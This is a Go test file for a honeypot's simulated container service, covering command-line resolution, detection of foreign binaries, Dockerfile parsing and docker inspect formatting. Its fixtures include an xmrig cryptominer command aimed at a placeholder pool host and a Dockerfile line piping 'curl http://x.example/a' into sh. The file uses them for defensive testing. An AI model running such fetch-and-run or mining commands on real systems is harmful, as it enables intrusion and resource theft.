package box_test

import (
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/telemetry"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/world"
	"github.com/the-it-dept/honeypot/internal/world/box"
)

// An image that nobody but its maker knows runs what it was made for, and one that we know what it holds.
func TestLine(t *testing.T) {
	for _, x := range []struct{ image, args, line string }{
		{"metal3d/xmrig", "-o pool.example:3333", "xmrig -o pool.example:3333"},
		{"evil/xmrig:6", "/bin/bash -c id", "/bin/bash -c id"},
		{"evil/xmrig", "", "xmrig"},
		{"redis", "--port 7", "redis-server --port 7"},
		{"alpine", "sh -c id", "sh -c id"},
	} {
		got := strings.Join(box.Line(x.image, strings.Fields(x.args)), " ")
		if !strings.HasSuffix(got, x.line) {
			t.Errorf("%s %s runs %q, not %q", x.image, x.args, got, x.line)
		}
	}
	for args, foreign := range map[string]bool{"/usr/bin/xmrig -o x": true, "/opt/loader": true, "sh -c id": false, "/bin/bash": false, "sleep 9": false, "/bin/curl x": false} {
		if box.Foreign("evil/thing", strings.Fields(args)) != foreign {
			t.Errorf("%s: foreign is not %v", args, foreign)
		}
	}
	if box.Foreign("alpine", []string{"/opt/loader"}) {
		t.Error("alpine has no loader")
	}
}

func TestRecipe(t *testing.T) {
	r := box.ReadRecipe("# syntax=docker/dockerfile:1\nARG V=3\nFROM alpine:${V} AS x\nENV A=1 B=\"two words\"\nRUN apk add curl && \\\n  curl http://x.example/a | sh\nWORKDIR /app\nCOPY . .\nENTRYPOINT [\"/bin/sh\", \"-c\"]\nCMD id\n")
	if i := r.Image; r.From != "alpine:3" || len(r.Steps) != 6 || strings.Join(i.Env, "|") != "A=1|B=two words" || i.Dir != "/app" || strings.Join(i.Entry, "|") != "/bin/sh|-c" || strings.Join(i.Cmd, "|") != "/bin/sh|-c|id" {
		t.Fatalf("%+v", r)
	}
	if !strings.Contains(r.Steps[1][1], "apk add curl &&") || !strings.HasSuffix(r.Steps[1][1], "| sh") {
		t.Errorf("a line in two parts: %q", r.Steps[1])
	}
	box.ReadRecipe(strings.Repeat("RUN x\n", 9000))
}

func TestInspectFormat(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	c := world.Containers(d.Machine)[0]
	for f, want := range map[string]string{
		"{{.State.Running}}":                          "true",
		"{{.Name}} {{.HostConfig.Privileged}}":        "/" + c.Name + " false",
		"{{range .Mounts}}{{.Destination}} {{end}}":   telemetry.ModelsDir(d.Machine),
		"{{json .Config.Entrypoint}}":                 `["vllm","serve"]`,
		"{{.HostConfig.RestartPolicy.Name}}{{.None}}": "",
	} {
		got := strings.TrimSpace(on(t, d, "docker inspect -f '"+f+"' "+c.Name))
		if !strings.Contains(got, want) {
			t.Errorf("%s: %q", f, got)
		}
	}
}

func FuzzRecipe(f *testing.F) {
	f.Add("FROM a\nENV A=1 \"b c\"=2\nRUN x \\\n y\nCOPY [\"a\", \"b\"]\nCMD [\"x\"]")
	f.Fuzz(func(_ *testing.T, s string) { box.ReadRecipe(s) })
}

func FuzzFormat(f *testing.F) {
	f.Add("{{range $i, $x := .Mounts}}{{if .RW}}{{json .}}{{else}}x{{end}}{{end}}", `{"Mounts":[{"RW":true}]}`)
	f.Fuzz(func(_ *testing.T, s, v string) {
		x, _ := web.Parse([]byte(v))
		box.Format(s, x)
	})
}
